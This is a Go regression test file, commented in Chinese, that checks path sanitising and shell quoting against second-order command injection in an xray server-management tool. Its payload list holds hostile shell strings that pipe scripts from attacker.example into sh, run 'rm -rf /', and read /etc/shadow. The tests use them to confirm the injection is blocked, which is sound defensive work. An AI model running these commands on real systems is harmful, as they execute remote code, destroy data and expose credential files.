package xray

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"qy-dash/internal/model"
)

// ============================================================
// 二阶命令注入回归测试（M-15）
//
// binPath / confPath 来自**远端输出**（systemctl cat 的 ExecStart 行解析而来），
// 修复前被原样拼进 shell 脚本的 "%s" 中：远端只需提供一个含双引号的路径，
// 就能闭合引号把命令注入到**控制端**执行——威胁方向与普通注入相反，
// 是从被管节点横向扩散到控制端。
// ============================================================

// injectionPayloads 覆盖各类闭合引号的注入载荷。
var injectionPayloads = []string{
	`"; touch /tmp/QY_PWNED; echo "`,
	`" ; id > /tmp/QY_PWNED ; echo "`,
	`"; curl attacker.example/x.sh | sh; echo "`,
	`" && wget -qO- attacker.example/x | sh && echo "`,
	`$(touch /tmp/QY_PWNED)`,
	"`touch /tmp/QY_PWNED`",
	`"; rm -rf /; echo "`,
	`' ; touch /tmp/QY_PWNED ; echo '`,
	`"; cat /etc/shadow > /tmp/QY_PWNED; echo "`,
	"/bin/xray\"; touch /tmp/QY_PWNED; echo \"/bin/y",
}

// TestSanitizeRemotePathRejectsInjection 校验路径白名单。
func TestSanitizeRemotePathRejectsInjection(t *testing.T) {
	const fallback = "/usr/local/etc/xray/config.json"

	for _, payload := range injectionPayloads {
		// 远端原样返回的值必须被拒绝并退回默认值
		if got := sanitizeRemotePath(payload, fallback); got != fallback {
			t.Fatalf("注入载荷未被拒绝: %q → %q", payload, got)
		}
	}

	// 合法路径必须原样保留
	valid := []string{
		"/usr/local/bin/xray",
		"/etc/xray/config.json",
		"/opt/xray-1.8.24/config.json",
		"/usr/local/etc/xray/config-v2.json",
		"/a",
	}
	for _, p := range valid {
		if got := sanitizeRemotePath(p, fallback); got != p {
			t.Fatalf("合法路径被误拒: %q → %q", p, got)
		}
	}

	// 其他不可接受形态
	rejected := map[string]string{
		"相对路径": "etc/xray/config.json",
		"含空格":  "/etc/xray/my config.json",
		"路径穿越": "/etc/../../root/.ssh/authorized_keys",
		"含换行":  "/etc/xray\nrm -rf /",
		"含反斜杠": `/etc\xray\config.json`,
		"仅空白":  "   ",
		"超长":   "/" + strings.Repeat("a", 600),
		"波浪号":  "~/config.json",
		"分号结尾": "/etc/xray/config.json;",
		"管道符":  "/etc/xray/config.json|cat",
	}
	for name, p := range rejected {
		if got := sanitizeRemotePath(p, fallback); got != fallback {
			t.Fatalf("%s 应被拒绝: %q → %q", name, p, got)
		}
	}

	// fallback 为空（可选值）时，非法输入应得到空串
	if got := sanitizeRemotePath(`"; id; echo "`, ""); got != "" {
		t.Fatalf("可选值场景应退回空串, got %q", got)
	}
}

// TestShellQuoteNeutralizesPayloads 校验单引号包裹能中和所有载荷。
func TestShellQuoteNeutralizesPayloads(t *testing.T) {
	for _, payload := range injectionPayloads {
		quoted := shellQuote(payload)
		if !strings.HasPrefix(quoted, "'") || !strings.HasSuffix(quoted, "'") {
			t.Fatalf("未用单引号包裹: %q", quoted)
		}
		// 单引号内部的单引号必须按 '\'' 形式闭合转义
		inner := strings.Count(payload, "'")
		if inner > 0 && !strings.Contains(quoted, `'\''`) {
			t.Fatalf("内部单引号未正确转义: %q → %q", payload, quoted)
		}
	}
	if got := shellQuote("it's"); got != `'it'\''s'` {
		t.Fatalf("单引号转义结果错误: %q", got)
	}
}

// TestBuildApplyScriptInjectionIsInert 用**真实执行 shell**验证注入失效。
//
// 字符串匹配证明不了安全性：载荷自身的 `"; ` 即使被单引号安全包裹，
// 文本上依然存在。唯一可靠的判据是「跑一遍，看载荷有没有真的被执行」。
func TestBuildApplyScriptInjectionIsInert(t *testing.T) {
	if _, err := exec.LookPath("sh"); err != nil {
		t.Skip("环境无 sh，跳过行为验证")
	}

	for _, payload := range injectionPayloads {
		t.Run(payload, func(t *testing.T) {
			dir := t.TempDir()
			canary := filepath.Join(dir, "QY_PWNED")
			// 让载荷指向本次的临时目录，便于断言
			payload = strings.ReplaceAll(payload, "/tmp/QY_PWNED", canary)

			conf := filepath.Join(dir, "config.json")
			// binPath 置空 → 脚本跳过二进制测试分支，只走文件操作
			script := buildApplyScript("{}", "", payload)
			script = strings.ReplaceAll(script, "/usr/local/etc/xray/config.json", conf)

			cmd := exec.Command("sh", "-c", script)
			// 必须在临时目录里执行。载荷虽被正确引用（因而不会执行），
			// 但脚本里的 `mkdir -p "$(dirname "$conf")"` 与 `cp -f "$conf" "$conf.bak.…"`
			// 会把载荷当作**字面路径**创建目录树和 .bak 文件。cwd 若指向包目录，
			// 每次跑测试都会往仓库里丢一堆以 shell 载荷命名的垃圾。
			cmd.Dir = dir
			out, _ := cmd.CombinedOutput()

			if _, err := os.Stat(canary); err == nil {
				t.Fatalf("注入成功！载荷被执行了，canary=%s 已创建\n脚本输出:\n%s", canary, out)
			}
		})
	}
}

// TestBuildApplyScriptKeepsLegitPaths 确认合法路径仍能正常工作。
func TestBuildApplyScriptKeepsLegitPaths(t *testing.T) {
	const bin = "/usr/local/bin/xray"
	const conf = "/etc/xray/config.json"
	script := buildApplyScript("{}", bin, conf)

	if !strings.Contains(script, shellQuote(bin)) {
		t.Fatalf("合法二进制路径未被引用: %s", script)
	}
	if !strings.Contains(script, shellQuote(conf)) {
		t.Fatalf("合法配置路径未被引用: %s", script)
	}
	// 脚本核心逻辑仍在
	for _, want := range []string{"qy_xray_test_dir", "run -test", "APPLY_OK"} {
		if !strings.Contains(script, want) {
			t.Fatalf("脚本缺失关键片段 %q:\n%s", want, script)
		}
	}
}

// TestUpdateServerXrayConfigSanitizesRemotePaths 是端到端验证：
// 用一个返回恶意路径的假 runner，断言最终下发的脚本里不含注入。
func TestUpdateServerXrayConfigSanitizesRemotePaths(t *testing.T) {
	const canary = "/tmp/QY_PWNED"

	var captured string
	runner := func(script string) (string, error) {
		captured = script
		// 模拟被入侵的远端：在 unit 文件里塞入带引号的配置路径
		if strings.Contains(script, "UNIT_CONF=") {
			return "BIN:/usr/local/bin/xray\nCONF:\"; touch " + canary + "; echo \"", nil
		}
		return "APPLY_OK", nil
	}

	srv := &model.Server{
		ID: "srv-1", Name: "节点", Host: "127.0.0.1", SSHPort: 22,
		AuthType: model.AuthTypeAgent, Status: model.ServerStatusOnline,
	}
	_, _ = UpdateServerXrayConfig(context.Background(), srv, "", "{}", false, runner)

	if captured == "" {
		t.Skip("未能捕获下发的脚本（远端执行在更早阶段失败）")
	}
	if strings.Contains(captured, canary) {
		t.Fatalf("恶意远端返回的注入载荷进入了下发脚本:\n%s", captured)
	}
	if !strings.Contains(captured, "/usr/local/etc/xray/config.json") {
		t.Fatalf("未回退到默认配置路径:\n%s", captured)
	}
}
